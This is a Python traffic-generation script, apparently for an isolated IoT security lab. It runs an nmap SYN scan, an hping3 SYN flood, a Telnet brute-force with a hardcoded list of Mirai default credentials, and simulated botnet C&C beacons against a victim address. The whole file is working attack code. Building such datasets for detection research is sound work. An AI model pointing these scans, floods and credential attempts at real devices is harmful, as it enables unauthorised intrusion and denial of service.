# -*- coding: utf-8 -*-
"""
Runs REAL attack tools from lab_attacker (172.28.0.30) against lab_victim (172.28.0.10)
inside the isolated --internal Docker network iot_lab_net:
  1. Real nmap TCP SYN scan (-sS -Pn --max-retries 0) across IoT & closed ports
  2. Real hping3 SYN flood burst (-S -p 80 -c 300 -i u5000)
  3. Real Telnet brute-force (30 TCP sessions to :2323 with default Mirai creds)
  4. Real C&C beacon sessions (15 TCP sessions to :4444/:6667/:8443 + 10 non-TLS to :443)
"""

import os
import socket
import subprocess
import time

TARGET = os.environ.get("VICTIM_IP", "172.30.99.10")
CREDS = [
    ("root", "vizxv"), ("admin", "admin"), ("root", "xc3511"),
    ("support", "support"), ("user", "user"), ("root", "123456"),
    ("root", "default"), ("admin", "1234"), ("root", "root"), ("ubnt", "ubnt"),
]


def run_cmd(label, cmd):
    print(f"[attacker] Running {label}: {' '.join(cmd)}", flush=True)
    res = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    print(f"[attacker] {label} rc={res.returncode} | stdout_tail={res.stdout[-200:].strip()!r}", flush=True)
    if res.returncode != 0 and res.stderr:
        print(f"[attacker] {label} stderr={res.stderr[-200:].strip()!r}", flush=True)


def run_telnet_bruteforce(n_sessions=30):
    ok = 0
    for i in range(n_sessions):
        u, pw = CREDS[i % len(CREDS)]
        try:
            s = socket.create_connection((TARGET, 2323), timeout=2.0)
            s.recv(128)
            s.sendall(f"{u}\r\n".encode())
            s.recv(128)
            s.sendall(f"{pw}\r\n".encode())
            s.recv(128)
            s.close()
            ok += 1
        except Exception:
            pass
        time.sleep(0.03)
    print(f"[attacker] telnet_bruteforce sessions={ok}/{n_sessions}", flush=True)


def run_cnc_beacons():
    ok = 0
    for port in (4444, 6667, 8443):
        for i in range(5):
            try:
                s = socket.create_connection((TARGET, port), timeout=2.0)
                if port == 6667:
                    s.recv(128)
                    s.sendall(f"NICK bot{i}\r\nUSER bot 0 * :iot\r\n".encode())
                else:
                    s.sendall(f"BEACON id=bot{i} arch=mips ts={int(time.time())}\n".encode())
                s.recv(128)
                time.sleep(0.05)
                s.close()
                ok += 1
            except Exception:
                pass
    # 10 custom non-TLS raw TCP sessions to :443 (like Torii per Avast report)
    ok_443 = 0
    for i in range(10):
        try:
            s = socket.create_connection((TARGET, 443), timeout=2.0)
            s.sendall(f"\xaa\x55\x00\x0cTORII_SIM_{i:02d}".encode())
            try:
                s.recv(128)
            except Exception:
                pass
            s.close()
            ok_443 += 1
        except Exception:
            pass
    print(f"[attacker] cnc_beacons 4444/6667/8443={ok}/15 | custom_443={ok_443}/10", flush=True)


def main():
    # Give victim & benign a brief head start
    time.sleep(2.0)
    run_cmd("nmap_syn_scan", [
        "nmap", "-sS", "-Pn", "--max-retries", "0", "-T4",
        "-p", "21-25,80,443,1883,2323,4444,5555,6667,7547,8080,8088,8443,37215,52869,1000-1150",
        TARGET,
    ])
    time.sleep(0.5)
    run_cmd("hping3_syn_flood", [
        "hping3", "-S", "-p", "80", "-c", "300", "-i", "u5000", TARGET,
    ])
    time.sleep(0.5)
    run_telnet_bruteforce(30)
    time.sleep(0.5)
    run_cnc_beacons()
    print("[attacker] ALL REAL ATTACK TRAFFIC COMPLETE", flush=True)


if __name__ == "__main__":
    main()
